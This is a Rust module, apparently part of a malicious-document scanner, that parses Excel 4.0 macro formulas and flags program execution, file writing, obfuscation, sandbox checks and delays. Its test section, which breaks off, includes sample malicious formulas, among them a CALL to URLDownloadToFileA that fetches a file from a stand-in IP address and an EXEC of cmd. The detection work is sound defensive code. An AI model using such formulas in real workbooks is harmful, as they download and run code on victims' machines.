//! Looks at what Excel 4.0 macros do.
//!
//! An Excel 4.0 macro is a sheet of formulas that are run from top to bottom. In the newer
//! files the formulas are text. In the older files a formula is a row of tokens, in which
//! the functions are numbers. In both, the functions that start programs, call Windows
//! libraries, write files, build formulas while running or ask about the system are noted.
//!
//! A formula is also taken apart into its pieces, so that what it builds from other cells
//! can be worked out (see `cells`).

use crate::document::DocumentFeatures;
use regex::Regex;
use std::sync::OnceLock;

/// How deep the pieces of a formula may be one inside the other.
const DEEPEST: usize = 32;
/// The most pieces that are joined with `&` in one place.
const MOST_JOINED: usize = 10_000;

/// The functions that are known, with their numbers in the older files as [MS-XLS] lists
/// them, and for those that always take the same number of arguments that number. The
/// number of arguments is needed to read a formula that is a row of tokens.
const FUNCTIONS: &[(u16, &str, Option<u8>)] = &[
    (1, "IF", None),
    (2, "ISNA", Some(1)),
    (3, "ISERROR", Some(1)),
    (4, "SUM", None),
    (8, "ROW", None),
    (9, "COLUMN", None),
    (10, "NA", Some(0)),
    (24, "ABS", Some(1)),
    (25, "INT", Some(1)),
    (26, "SIGN", Some(1)),
    (27, "ROUND", Some(2)),
    (30, "REPT", Some(2)),
    (31, "MID", Some(3)),
    (32, "LEN", Some(1)),
    (33, "VALUE", Some(1)),
    (34, "TRUE", Some(0)),
    (35, "FALSE", Some(0)),
    (36, "AND", None),
    (37, "OR", None),
    (38, "NOT", Some(1)),
    (39, "MOD", Some(2)),
    (48, "TEXT", Some(2)),
    (53, "GOTO", Some(1)),
    (54, "HALT", None),
    (55, "RETURN", None),
    (63, "RAND", Some(0)),
    (65, "DATE", Some(3)),
    (66, "TIME", Some(3)),
    (67, "DAY", Some(1)),
    (68, "MONTH", Some(1)),
    (69, "YEAR", Some(1)),
    (70, "WEEKDAY", None),
    (71, "HOUR", Some(1)),
    (72, "MINUTE", Some(1)),
    (73, "SECOND", Some(1)),
    (74, "NOW", Some(0)),
    (76, "ROWS", Some(1)),
    (77, "COLUMNS", Some(1)),
    (78, "OFFSET", None),
    (79, "ABSREF", Some(2)),
    (80, "RELREF", Some(2)),
    (81, "ARGUMENT", None),
    (82, "SEARCH", None),
    (84, "ERROR", None),
    (85, "STEP", Some(0)),
    (86, "TYPE", Some(1)),
    (87, "ECHO", None),
    (88, "SET.NAME", None),
    (89, "CALLER", Some(0)),
    (90, "DEREF", Some(1)),
    (91, "WINDOWS", None),
    (93, "DOCUMENTS", None),
    (94, "ACTIVE.CELL", Some(0)),
    (95, "SELECTION", Some(0)),
    (96, "RESULT", None),
    (100, "CHOOSE", None),
    (104, "INPUT", None),
    (106, "GET.FORMULA", Some(1)),
    (108, "SET.VALUE", Some(2)),
    (110, "EXEC", None),
    (111, "CHAR", Some(1)),
    (112, "LOWER", Some(1)),
    (113, "UPPER", Some(1)),
    (114, "PROPER", Some(1)),
    (115, "LEFT", None),
    (116, "RIGHT", None),
    (117, "EXACT", Some(2)),
    (118, "TRIM", Some(1)),
    (119, "REPLACE", Some(4)),
    (120, "SUBSTITUTE", None),
    (121, "CODE", Some(1)),
    (123, "DIRECTORY", None),
    (124, "FIND", None),
    (126, "ISERR", Some(1)),
    (127, "ISTEXT", Some(1)),
    (128, "ISNUMBER", Some(1)),
    (129, "ISBLANK", Some(1)),
    (130, "T", Some(1)),
    (131, "N", Some(1)),
    (132, "FOPEN", None),
    (133, "FCLOSE", Some(1)),
    (134, "FSIZE", Some(1)),
    (135, "FREADLN", Some(1)),
    (136, "FREAD", Some(2)),
    (137, "FWRITELN", Some(2)),
    (138, "FWRITE", Some(2)),
    (139, "FPOS", None),
    (146, "REFTEXT", None),
    (147, "TEXTREF", None),
    (148, "INDIRECT", None),
    (149, "REGISTER", None),
    (150, "CALL", None),
    (162, "CLEAN", Some(1)),
    (166, "FILES", None),
    (171, "FOR", None),
    (172, "WHILE", Some(1)),
    (173, "BREAK", Some(0)),
    (174, "NEXT", Some(0)),
    (175, "INITIATE", Some(2)),
    (176, "REQUEST", Some(2)),
    (177, "POKE", Some(3)),
    (178, "EXECUTE", Some(2)),
    (179, "TERMINATE", Some(1)),
    (185, "GET.CELL", None),
    (186, "GET.WORKSPACE", Some(1)),
    (187, "GET.WINDOW", None),
    (188, "GET.DOCUMENT", None),
    (191, "GET.NOTE", None),
    (192, "NOTE", None),
    (212, "ROUNDUP", Some(2)),
    (213, "ROUNDDOWN", Some(2)),
    (221, "TODAY", Some(0)),
    (223, "ELSE", Some(0)),
    (224, "ELSE.IF", Some(1)),
    (225, "END.IF", Some(0)),
    (226, "FOR.CELL", None),
    (257, "EVALUATE", Some(1)),
    (262, "APP.TITLE", None),
    (263, "WINDOW.TITLE", None),
    (267, "REGISTER.ID", None),
    (268, "GET.WORKBOOK", None),
    (336, "CONCATENATE", None),
    // Commands have the highest bit set
    (0x8000, "BEEP", None),
    (0x8001, "OPEN", None),
    (0x8003, "CLOSE.ALL", None),
    (0x8004, "SAVE", None),
    (0x8005, "SAVE.AS", None),
    (0x8006, "FILE.DELETE", None),
    (0x800a, "QUIT", None),
    (0x8010, "CLOSE", None),
    (0x8011, "RUN", None),
    (0x805d, "HIDE", None),
    (0x805e, "UNHIDE", None),
    (0x8060, "FORMULA", None),
    (0x8061, "FORMULA.FILL", None),
    (0x8062, "FORMULA.ARRAY", None),
    (0x8067, "ACTIVATE", None),
    (0x806d, "SELECT", None),
    (0x8076, "ALERT", None),
    (0x807a, "MESSAGE", None),
    (0x807d, "APP.ACTIVATE", None),
    (0x8083, "SEND.KEYS", None),
    (0x8094, "ON.TIME", None),
    (0x8095, "WAIT", None),
    (0x80ac, "APP.MINIMIZE", None),
    (0x80ad, "APP.MAXIMIZE", None),
    (0x8123, "WORKBOOK.SELECT", None),
    (0x8124, "WORKBOOK.ACTIVATE", None),
    (0x817f, "WORKBOOK.HIDE", None),
    (0x8180, "WORKBOOK.UNHIDE", None),
];

/// What a formula works with: a number, a text, or true and false.
#[derive(Debug, Clone, PartialEq)]
pub enum Value {
    Number(f64),
    Text(String),
    Bool(bool),
}

/// The sheet that a reference to a cell names.
#[derive(Debug, Clone, PartialEq)]
pub enum Sheet {
    /// The sheet the formula is in.
    Same,
    Named(String),
    /// The number of an entry in the workbook's list of links to sheets.
    Linked(usize),
}

/// A formula, taken apart.
#[derive(Debug, Clone, PartialEq)]
pub enum Expr {
    Value(Value),
    /// An argument that is left out.
    Missing,
    /// A cell. Of an area, its first cell.
    Cell {
        sheet: Sheet,
        row: u32,
        column: u32,
    },
    Name(String),
    /// A defined name, by its number in the workbook's list, which starts at 1.
    Defined(usize),
    Unary(char, Box<Expr>),
    Binary(&'static str, Box<Expr>, Box<Expr>),
    /// Texts joined with `&`.
    Join(Vec<Expr>),
    Call(String, Vec<Expr>),
    /// Something that is not understood.
    Unknown,
}

/// A whole number is written without a point.
pub fn number_text(number: f64) -> String {
    match number.fract() == 0.0 && number.abs() < 1e15 {
        true => format!("{}", number as i64),
        false => format!("{number}"),
    }
}

/// The letters of a column: 0 is A, 26 is AA.
pub fn column(mut index: u32) -> String {
    let mut letters = Vec::new();
    loop {
        letters.push(b'A' + (index % 26) as u8);
        if index < 26 {
            break;
        }
        index = index / 26 - 1;
    }
    letters.reverse();
    String::from_utf8_lossy(&letters).to_string()
}

/// One side of an operator: in brackets if it has operators of its own.
fn side(side: &Expr) -> String {
    match side {
        Expr::Binary(..) | Expr::Join(_) => format!("({})", show(side)),
        _ => show(side),
    }
}

/// A formula as text, as Excel shows it.
pub fn show(formula: &Expr) -> String {
    match formula {
        Expr::Value(Value::Number(number)) => number_text(*number),
        Expr::Value(Value::Text(text)) => format!("\"{}\"", text.replace('"', "\"\"")),
        Expr::Value(Value::Bool(true)) => "TRUE".into(),
        Expr::Value(Value::Bool(false)) => "FALSE".into(),
        Expr::Missing => String::new(),
        Expr::Cell {
            sheet,
            row,
            column: at,
        } => {
            let cell = format!("{}{}", column(*at), row.saturating_add(1));
            match sheet {
                Sheet::Named(name) => format!("{name}!{cell}"),
                _ => cell,
            }
        }
        Expr::Name(name) => name.clone(),
        Expr::Defined(number) => format!("name{number}"),
        Expr::Unary('%', inner) => format!("{}%", side(inner)),
        Expr::Unary(sign, inner) => format!("{sign}{}", side(inner)),
        Expr::Binary(sign, left, right) => format!("{}{sign}{}", side(left), side(right)),
        Expr::Join(pieces) => pieces.iter().map(show).collect::<Vec<_>>().join("&"),
        Expr::Call(name, arguments) => format!(
            "{name}({})",
            arguments.iter().map(show).collect::<Vec<_>>().join(",")
        ),
        Expr::Unknown => "?".into(),
    }
}

/// The names of the functions that a formula calls.
fn called(formula: &Expr, names: &mut Vec<String>) {
    match formula {
        Expr::Unary(_, inner) => called(inner, names),
        Expr::Binary(_, left, right) => {
            called(left, names);
            called(right, names);
        }
        Expr::Join(pieces) => pieces.iter().for_each(|piece| called(piece, names)),
        Expr::Call(name, arguments) => {
            names.push(name.clone());
            arguments
                .iter()
                .for_each(|argument| called(argument, names));
        }
        _ => {}
    }
}

/// What `GET.WORKSPACE` is asked for with a number, for those numbers that macros ask to
/// find out whether a person sits at the computer.
pub fn asked(number: f64) -> Option<&'static str> {
    Some(match number as i64 {
        1 => "the name and version of the system",
        2 => "the version of Excel",
        13 => "the width of the window",
        14 => "the height of the window",
        15 => "whether the window is made small or large",
        16 => "the free memory",
        17 => "the memory in all",
        19 => "whether there is a mouse",
        23 => "the folder that Excel starts in",
        26 => "the name of the user",
        31 => "whether the macro is run in single steps",
        42 => "whether the computer can play sounds",
        _ => return None,
    })
}

/// The place of a cell that is written as text: `B5` or `$B$5`, or with the row and the
/// column as numbers, `R5C2`, where `R[1]C` counts from the cell `base` that the formula is
/// in. Given are the row and the column, which start at 0.
pub fn cell_at(text: &str, base: Option<(u32, u32)>) -> Option<(u32, u32)> {
    let text = text.replace('$', "");
    let bytes = text.as_bytes();
    // A number, or a number of steps in brackets, or nothing
    let part = |at: &mut usize, from: Option<u32>| -> Option<u32> {
        let start = *at;
        if bytes.get(*at) == Some(&b'[') {
            let end = start + text[start..].find(']')?;
            *at = end + 1;
            let steps: i64 = text[start + 1..end].parse().ok()?;
            return u32::try_from(from? as i64 + steps).ok();
        }
        while bytes.get(*at).is_some_and(u8::is_ascii_digit) {
            *at += 1;
        }
        match start == *at {
            true => from,
            false => text[start..*at].parse::<u32>().ok()?.checked_sub(1),
        }
    };
    if matches!(bytes.first(), Some(b'R' | b'r')) {
        let mut at = 1;
        if let Some(row) = part(&mut at, base.map(|base| base.0)) {
            if matches!(bytes.get(at), Some(b'C' | b'c')) {
                at += 1;
                if let Some(column) = part(&mut at, base.map(|base| base.1)) {
                    if at == bytes.len() {
                        return Some((row, column));
                    }
                }
            }
        }
    }
    let letters = bytes
        .iter()
        .take_while(|byte| byte.is_ascii_alphabetic())
        .count();
    let digits = &text[letters..];
    if !(1..=3).contains(&letters) || !(1..=7).contains(&digits.len()) {
        return None;
    }
    let column = bytes[..letters].iter().fold(0u32, |column, letter| {
        column * 26 + (letter.to_ascii_uppercase() - b'A') as u32 + 1
    });
    let row: u32 = digits.parse().ok()?;
    Some((row.checked_sub(1)?, column - 1))
}

/// Reads a formula that is written as text.
struct Parser<'a> {
    text: &'a str,
    at: usize,
    base: Option<(u32, u32)>,
    depth: usize,
}

impl Parser<'_> {
    fn peek(&mut self) -> Option<u8> {
        let bytes = self.text.as_bytes();
        while bytes.get(self.at).is_some_and(u8::is_ascii_whitespace) {
            self.at += 1;
        }
        bytes.get(self.at).copied()
    }

    fn next_is(&self, byte: u8) -> bool {
        self.text.as_bytes().get(self.at + 1) == Some(&byte)
    }

    /// Operators bind in this order: comparisons, `&`, `+ -`, `* /`, `^`.
    fn expression(&mut self, least: u8) -> Option<Expr> {
        self.depth += 1;
        if self.depth > DEEPEST {
            return None;
        }
        let mut left = self.unary()?;
        loop {
            let (sign, power): (&'static str, u8) = match self.peek() {
                Some(b'=') => ("=", 1),
                Some(b'<') if self.next_is(b'>') => ("<>", 1),
                Some(b'<') if self.next_is(b'=') => ("<=", 1),
                Some(b'<') => ("<", 1),
                Some(b'>') if self.next_is(b'=') => (">=", 1),
                Some(b'>') => (">", 1),
                Some(b'&') => ("&", 2),
                Some(b'+') => ("+", 3),
                Some(b'-') => ("-", 3),
                Some(b'*') => ("*", 4),
                Some(b'/') => ("/", 4),
                Some(b'^') => ("^", 5),
                _ => break,
            };
            if power < least {
                break;
            }
            self.at += sign.len();
            let right = self.expression(power + 1)?;
            left = joined(sign, left, right)?;
        }
        self.depth -= 1;
        Some(left)
    }

    fn unary(&mut self) -> Option<Expr> {
        let mut signs = Vec::new();
        while let Some(sign @ (b'-' | b'+')) = self.peek() {
            signs.push(sign);
            self.at += 1;
            if signs.len() > DEEPEST {
                return None;
            }
        }
        let mut inner = self.primary()?;
        while self.peek() == Some(b'%') {
            self.at += 1;
            inner = Expr::Unary('%', Box::new(inner));
        }
        for sign in signs.into_iter().rev() {
            if sign == b'-' {
                inner = Expr::Unary('-', Box::new(inner));
            }
        }
        Some(inner)
    }

    /// A name: letters, digits and `_ . $ \ ?`, and the steps of a reference in brackets.
    fn word(&mut self) -> &str {
        let bytes = self.text.as_bytes();
        let start = self.at;
        while let Some(&byte) = bytes.get(self.at) {
            let in_word = byte.is_ascii_alphanumeric()
                || matches!(byte, b'_' | b'.' | b'$' | b'\\' | b'?')
                || byte >= 0x80;
            if byte == b'[' {
                let steps = bytes[self.at + 1..]
                    .iter()
                    .take_while(|byte| byte.is_ascii_digit() || **byte == b'-')
                    .count();
                if bytes.get(self.at + 1 + steps) != Some(&b']') {
                    break;
                }
                self.at += steps + 2;
            } else if in_word {
                self.at += 1;
            } else {
                break;
            }
        }
        &self.text[start..self.at]
    }

    /// A reference to a cell, after the name of its sheet if it has one.
    fn reference(&mut self, sheet: Sheet) -> Option<Expr> {
        let word = self.word().to_string();
        let (row, column) = cell_at(&word, self.base)?;
        self.rest_of_area();
        Some(Expr::Cell { sheet, row, column })
    }

    /// Of an area only the first cell is kept: its end is passed over.
    fn rest_of_area(&mut self) {
        if self.text.as_bytes().get(self.at) == Some(&b':') {
            self.at += 1;
            self.word();
            if self.text.as_bytes().get(self.at) == Some(&b'!') {
                self.at += 1;
                self.word();
            }
        }
    }

    fn primary(&mut self) -> Option<Expr> {
        let bytes = self.text.as_bytes();
        match self.peek()? {
            b'"' => {
                let mut text = String::new();
                let mut start = self.at + 1;
                loop {
                    let end = start + self.text[start..].find('"')?;
                    text.push_str(&self.text[start..end]);
                    if bytes.get(end + 1) != Some(&b'"') {
                        self.at = end + 1;
                        break;
                    }
                    text.push('"');
                    start = end + 2;
                }
                Some(Expr::Value(Value::Text(text)))
            }
            b'0'..=b'9' | b'.' => {
                let start = self.at;
                let digits = |at: &mut usize| {
                    while bytes.get(*at).is_some_and(u8::is_ascii_digit) {
                        *at += 1;
                    }
                };
                digits(&mut self.at);
                if bytes.get(self.at) == Some(&b'.') {
                    self.at += 1;
                    digits(&mut self.at);
                }
                if matches!(bytes.get(self.at), Some(b'E' | b'e')) {
                    let mut at = self.at + 1;
                    if matches!(bytes.get(at), Some(b'+' | b'-')) {
                        at += 1;
                    }
                    if bytes.get(at).is_some_and(u8::is_ascii_digit) {
                        digits(&mut at);
                        self.at = at;
                    }
                }
                let number = self.text[start..self.at].parse().ok()?;
                Some(Expr::Value(Value::Number(number)))
            }
            b'(' => {
                self.at += 1;
                let inner = self.expression(0)?;
                (self.peek()? == b')').then(|| self.at += 1)?;
                Some(inner)
            }
            b'\'' => {
                let end = self.at + 1 + self.text[self.at + 1..].find("'!")?;
                let sheet = self.text[self.at + 1..end].replace("''", "'");
                self.at = end + 2;
                self.reference(Sheet::Named(sheet))
            }
            b'{' => {
                self.at += self.text[self.at..].find('}')? + 1;
                Some(Expr::Unknown)
            }
            b'#' => {
                self.at += 1;
                while bytes
                    .get(self.at)
                    .is_some_and(|byte| byte.is_ascii_alphanumeric() || b"/!?".contains(byte))
                {
                    self.at += 1;
                }
                Some(Expr::Unknown)
            }
            _ => {
                let word = self.word().to_string();
                if word.is_empty() {
                    return None;
                }
                if bytes.get(self.at) == Some(&b'!') {
                    self.at += 1;
                    return self.reference(Sheet::Named(word));
                }
                if self.peek() == Some(b'(') {
                    self.at += 1;
                    return self.call(word.to_ascii_uppercase());
                }
                if let Some((row, column)) = cell_at(&word, self.base) {
                    self.rest_of_area();
                    return Some(Expr::Cell {
                        sheet: Sheet::Same,
                        row,
                        column,
                    });
                }
                Some(match word.to_ascii_uppercase().as_str() {
                    "TRUE" => Expr::Value(Value::Bool(true)),
                    "FALSE" => Expr::Value(Value::Bool(false)),
                    _ => Expr::Name(word),
                })
            }
        }
    }

    /// The arguments of a function, after the opening bracket.
    fn call(&mut self, name: String) -> Option<Expr> {
        let mut arguments = Vec::new();
        if self.peek()? == b')' {
            self.at += 1;
            return Some(Expr::Call(name, arguments));
        }
        loop {
            arguments.push(match self.peek()? {
                b',' | b')' => Expr::Missing,
                _ => self.expression(0)?,
            });
            match self.peek()? {
                b',' if arguments.len() < 255 => self.at += 1,
                b')' => {
                    self.at += 1;
                    return Some(Expr::Call(name, arguments));
                }
                _ => return None,
            }
        }
    }
}

/// Two sides and what stands between them. Texts that are joined are kept in one list,
/// however many they are.
fn joined(sign: &'static str, left: Expr, right: Expr) -> Option<Expr> {
    if sign != "&" {
        return Some(Expr::Binary(sign, Box::new(left), Box::new(right)));
    }
    let mut pieces = match left {
        Expr::Join(pieces) => pieces,
        left => vec![left],
    };
    pieces.push(right);
    (pieces.len() <= MOST_JOINED).then_some(Expr::Join(pieces))
}

/// Takes a formula apart that is written as text. `base` is the cell it is in, which a
/// formula needs that names cells by steps from its own.
pub fn parse(text: &str, base: Option<(u32, u32)>) -> Option<Expr> {
    let text = text.trim();
    let mut parser = Parser {
        text: text.strip_prefix('=').unwrap_or(text),
        at: 0,
        base,
        depth: 0,
    };
    let formula = parser.expression(0)?;
    parser.peek().is_none().then_some(formula)
}

/// Notes what the functions of one formula say. `shown` is the formula as it is reported.
fn noted(features: &mut DocumentFeatures, place: &str, functions: &[String], shown: &str) {
    let has = |names: &[&str]| functions.iter().any(|name| names.contains(&name.as_str()));
    let evidence = format!("{place}: {shown}");
    if has(&["EXEC", "CALL", "REGISTER", "REGISTER.ID"]) {
        features.found(
            "xlm_runs_program",
            "An Excel 4.0 macro runs a program or calls a function of a Windows library",
            6,
            &evidence,
        );
    }
    if has(&["FOPEN", "FWRITE", "FWRITELN"]) {
        features.found(
            "xlm_writes_file",
            "An Excel 4.0 macro writes a file",
            2,
            &evidence,
        );
    }
    let characters = functions.iter().filter(|name| *name == "CHAR").count();
    if has(&[
        "FORMULA",
        "FORMULA.FILL",
        "FORMULA.ARRAY",
        "GET.NOTE",
        "EVALUATE",
    ]) || characters >= 3
    {
        features.found(
            "xlm_obfuscation",
            "An Excel 4.0 macro builds its formulas or its text while it runs, which hides what it does",
            2,
            &evidence,
        );
    }
    if has(&[
        "GET.WORKSPACE",
        "GET.CELL",
        "GET.DOCUMENT",
        "GET.WINDOW",
        "GET.WORKBOOK",
    ]) {
        features.found(
            "xlm_checks_environment",
            "An Excel 4.0 macro asks about the system it runs on, as macros do to hide from analysis",
            2,
            &evidence,
        );
    }
    if has(&["WORKBOOK.HIDE", "HIDE"]) {
        features.found(
            "xlm_hides_sheet",
            "An Excel 4.0 macro hides a sheet or a window while it runs",
            1,
            &evidence,
        );
    }
    if has(&["ON.TIME", "WAIT"]) {
        features.found(
            "xlm_waits",
            "An Excel 4.0 macro waits, or sets a time at which it goes on, as macros do to outlast analysis",
            1,
            &evidence,
        );
    }
}

/// Looks at a formula that is written as text, as in the newer files. Given back is the
/// formula taken apart, if it could be.
pub fn text_formula(features: &mut DocumentFeatures, place: &str, formula: &str) -> Option<Expr> {
    static NAMES: OnceLock<Regex> = OnceLock::new();
    let parsed = parse(formula, None);
    let mut functions = Vec::new();
    match &parsed {
        Some(parsed) => called(parsed, &mut functions),
        // A formula that could not be taken apart is searched for the names
        None => {
            let names = NAMES.get_or_init(|| {
                Regex::new(r"(?i-u)\b(EXEC|CALL|REGISTER(?:\.ID)?|FOPEN|FWRITE(?:LN)?|FORMULA(?:\.FILL|\.ARRAY)?|CHAR|EVALUATE|GET\.(?:WORKSPACE|CELL|DOCUMENT|WINDOW|WORKBOOK|NOTE)|WORKBOOK\.HIDE|ON\.TIME|WAIT)\s*\(")
                    .expect("a fixed pattern")
            });
            functions.extend(
                names
                    .captures_iter(formula)
                    .map(|found| found[1].to_ascii_uppercase()),
            );
        }
    }
    if !functions.is_empty() {
        noted(features, place, &functions, formula.trim());
    }
    features.text.push_str(formula);
    features.text.push('\n');
    parsed
}

/// The pieces of a formula that are read so far from its tokens, each with how deep it is.
/// `None` once the formula cannot be put together.
type Stack = Option<Vec<(Expr, usize)>>;

fn push(stack: &mut Stack, piece: Expr) {
    if let Some(pieces) = stack {
        pieces.push((piece, 1));
    }
}

/// Puts the last `count` pieces together into one.
fn put(stack: &mut Stack, count: usize, together: impl FnOnce(Vec<Expr>) -> Option<Expr>) {
    let Some(pieces) = stack else {
        return;
    };
    if pieces.len() < count {
        *stack = None;
        return;
    }
    let last = pieces.split_off(pieces.len() - count);
    let depth = last.iter().map(|piece| piece.1).max().unwrap_or(0) + 1;
    match together(last.into_iter().map(|piece| piece.0).collect()) {
        Some(piece) if depth <= DEEPEST => pieces.push((piece, depth)),
        _ => *stack = None,
    }
}

/// Looks at a formula that is a row of tokens, as in the older files and, with rows of four
/// bytes (`wide_rows`), in the binary workbooks. Given back is the formula taken apart, if
/// it could be.
pub fn token_formula(
    features: &mut DocumentFeatures,
    place: &str,
    tokens: &[u8],
    wide_rows: bool,
) -> Option<Expr> {
    const SIGNS: [&str; 12] = [
        "+", "-", "*", "/", "^", "&", "<", "<=", "=", ">=", ">", "<>",
    ];
    let mut functions: Vec<u16> = Vec::new();
    let mut texts = Vec::new();
    let mut stack: Stack = Some(Vec::new());
    let u16_at = |at: usize| {
        tokens
            .get(at..at + 2)
            .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
    };
    let u32_at = |at: usize| {
        tokens
            .get(at..at + 4)
            .map(|four| u32::from_le_bytes([four[0], four[1], four[2], four[3]]))
    };
    // A cell: its row in two or in four bytes, then its column with two flags
    let cell = |at: usize, sheet: Sheet, columns_after: usize| {
        let row = match wide_rows {
            true => u32_at(at),
            false => u16_at(at).map(u32::from),
        };
        let column = u16_at(at + columns_after).map(|column| (column & 0x3fff) as u32);
        match (row, column) {
            (Some(row), Some(column)) => Expr::Cell { sheet, row, column },
            _ => Expr::Unknown,
        }
    };
    let row_size = if wide_rows { 4 } else { 2 };
    let mut at = 0;
    while let Some(&token) = tokens.get(at) {
        at += 1;
        // The tokens from 0x40 on are those from 0x20 on with another kind of result
        let token = match token {
            0x40..=0x7f => token & 0x1f | 0x20,
            token => token,
        };
        let size = match token {
            0x01 | 0x02 => {
                push(&mut stack, Expr::Unknown);
                4
            }
            0x03..=0x0e => {
                let sign = SIGNS[token as usize - 3];
                put(&mut stack, 2, |mut sides| {
                    let right = sides.pop()?;
                    joined(sign, sides.pop()?, right)
                });
                0
            }
            0x0f..=0x11 => {
                put(&mut stack, 2, |_| Some(Expr::Unknown));
                0
            }
            0x12 | 0x15 => 0,
            0x13 | 0x14 => {
                let sign = if token == 0x13 { '-' } else { '%' };
                put(&mut stack, 1, |mut inner| {
                    Some(Expr::Unary(sign, Box::new(inner.pop()?)))
                });
                0
            }
            0x16 => {
                push(&mut stack, Expr::Missing);
                0
            }
            0x17 => {
                // Text: its length, in the older files whether it has two bytes a
                // character, and the characters
                let (count, flags, start) = match wide_rows {
                    true => (u16_at(at).map(usize::from), Some(1), 2),
                    false => (
                        tokens.get(at).map(|&count| count as usize),
                        tokens.get(at + 1).copied(),
                        2,
                    ),
                };
                let (Some(count), Some(flags)) = (count, flags) else {
                    stack = None;
                    break;
                };
                let length = count * if flags & 1 != 0 { 2 } else { 1 };
                let Some(bytes) = tokens.get(at + start..at + start + length) else {
                    stack = None;
                    break;
                };
                let text: String = match flags & 1 != 0 {
                    true => {
                        let units: Vec<u16> = bytes
                            .chunks_exact(2)
                            .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
                            .collect();
                        String::from_utf16_lossy(&units)
                    }
                    false => bytes.iter().map(|&byte| byte as char).collect(),
                };
                texts.push(text.clone());
                push(&mut stack, Expr::Value(Value::Text(text)));
                start + length
            }
            0x19 => match (tokens.get(at), u16_at(at + 1)) {
                (Some(flags), Some(count)) if flags & 0x04 != 0 => 3 + (count as usize + 1) * 2,
                // A sum of one argument is written in this short form
                (Some(flags), _) if flags & 0x10 != 0 => {
                    put(&mut stack, 1, |inner| Some(Expr::Call("SUM".into(), inner)));
                    3
                }
                _ => 3,
            },
            0x1c => {
                push(&mut stack, Expr::Unknown);
                1
            }
            0x1d => {
                let value = tokens.get(at).is_some_and(|&byte| byte != 0);
                push(&mut stack, Expr::Value(Value::Bool(value)));
                1
            }
            0x1e => {
                let number = u16_at(at).unwrap_or(0) as f64;
                push(&mut stack, Expr::Value(Value::Number(number)));
                2
            }
            0x1f => {
                match tokens.get(at..at + 8) {
                    Some(eight) => {
                        let number = f64::from_le_bytes(eight.try_into().expect("eight bytes"));
                        push(&mut stack, Expr::Value(Value::Number(number)));
                    }
                    None => stack = None,
                }
                8
            }
            0x20 => {
                push(&mut stack, Expr::Unknown);
                if wide_rows {
                    14
                } else {
                    7
                }
            }
            0x21 => {
                functions.extend(u16_at(at));
                let known =
                    u16_at(at).and_then(|number| FUNCTIONS.iter().find(|known| known.0 == number));
                match known {
                    Some(&(_, name, Some(count))) => put(&mut stack, count as usize, |arguments| {
                        Some(Expr::Call(name.into(), arguments))
                    }),
                    // How many arguments it takes is not known
                    _ => stack = None,
                }
                2
            }
            0x22 => {
                functions.extend(u16_at(at + 1));
                match (tokens.get(at), u16_at(at + 1)) {
                    (Some(&count), Some(number)) => {
                        put(&mut stack, (count & 0x7f) as usize, |mut arguments| {
                            let name = match FUNCTIONS.iter().find(|known| known.0 == number) {
                                Some(known) => known.1.to_string(),
                                // A function of an add-in: its name is the first argument
                                None if number == 255 && !arguments.is_empty() => {
                                    show(&arguments.remove(0)).to_ascii_uppercase()
                                }
                                None => format!("FUNCTION.{number}"),
                            };
                            Some(Expr::Call(name, arguments))
                        })
                    }
                    _ => stack = None,
                }
                3
            }
            0x23 => {
                let number = match wide_rows {
                    true => u32_at(at).map(|number| number as usize),
                    false => u16_at(at).map(usize::from),
                };
                push(&mut stack, number.map_or(Expr::Unknown, Expr::Defined));
                4
            }
            0x24 => {
                push(&mut stack, cell(at, Sheet::Same, row_size));
                row_size + 2
            }
            0x25 => {
                push(&mut stack, cell(at, Sheet::Same, row_size * 2));
                row_size * 2 + 4
            }
            0x26..=0x28 => 6,
            0x29 => 2,
            0x2a | 0x2c => {
                push(&mut stack, Expr::Unknown);
                row_size + 2
            }
            0x2b | 0x2d => {
                push(&mut stack, Expr::Unknown);
                row_size * 2 + 4
            }
            0x39 => {
                push(&mut stack, Expr::Unknown);
                6
            }
            0x3a | 0x3b => {
                let sheet = u16_at(at).map_or(Sheet::Same, |link| Sheet::Linked(link as usize));
                let rows = if token == 0x3a {
                    row_size
                } else {
                    row_size * 2
                };
                push(&mut stack, cell(at + 2, sheet, rows));
                2 + rows + if token == 0x3a { 2 } else { 4 }
            }
            0x3c => {
                push(&mut stack, Expr::Unknown);
                row_size + 4
            }
            0x3d => {
                push(&mut stack, Expr::Unknown);
                row_size * 2 + 6
            }
            _ => {
                // A token that is not known: what follows cannot be told
                stack = None;
                break;
            }
        };
        at += size;
    }
    if at > tokens.len() {
        stack = None; // the last token is cut off
    }
    let formula = stack
        .filter(|pieces| pieces.len() == 1)
        .and_then(|mut pieces| pieces.pop())
        .map(|piece| piece.0);

    let names: Vec<String> = functions
        .iter()
        .filter_map(|number| FUNCTIONS.iter().find(|known| known.0 == *number))
        .map(|known| known.1.to_string())
        .collect();
    if !names.is_empty() {
        let shown = match &formula {
            Some(formula) => show(formula),
            None => {
                let mut different = names.clone();
                different.dedup();
                match texts.is_empty() {
                    true => different.join(", "),
                    false => format!("{} with \"{}\"", different.join(", "), texts.join("\", \"")),
                }
            }
        };
        noted(features, place, &names, &shown);
    }
    for text in texts {
        features.text.push_str(&text);
        features.text.push('\n');
    }
    formula
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(features: &DocumentFeatures) -> Vec<&str> {
        features
            .indicators
            .iter()
            .map(|indicator| indicator.id.as_str())
            .collect()
    }

    #[test]
    fn formulas_as_text_are_searched() {
        let mut features = DocumentFeatures::default();
        text_formula(&mut features, "A1", "EXEC(\"cmd /c calc\")");
        text_formula(&mut features, "A2", "call(\"urlmon\",\"URLDownloadToFileA\",\"JJCCJJ\",0,\"http://198.51.100.7/a\",\"c:\\a\",0,0)");
        text_formula(
            &mut features,
            "A3",
            "FORMULA.FILL(CHAR(61)&CHAR(69)&CHAR(88), B1)",
        );
        text_formula(
            &mut features,
            "A4",
            "IF(GET.WORKSPACE(13)<770, CLOSE(FALSE),)",
        );
        text_formula(
            &mut features,
            "A5",
            "FWRITELN(FOPEN(\"c:\\a.vbs\", 3), \"x\")",
        );
        // Harmless, and names inside other names
        text_formula(&mut features, "A6", "SUM(B1:B5)+RECALL(1)+EXECUTE.ME()");
        text_formula(&mut features, "A7", "HALT()");
        assert_eq!(
            ids(&features),
            [
                "xlm_runs_program",
                "xlm_obfuscation",
                "xlm_checks_environment",
                "xlm_writes_file"
            ]
        );
        assert_eq!(features.indicators[0].count, 2);
        assert_eq!(
            features.indicators[0].evidence[0],
            "A1: EXEC(\"cmd /c calc\")"
        );
        assert!(features.text.contains("http://198.51.100.7/a"));
    }

    #[test]
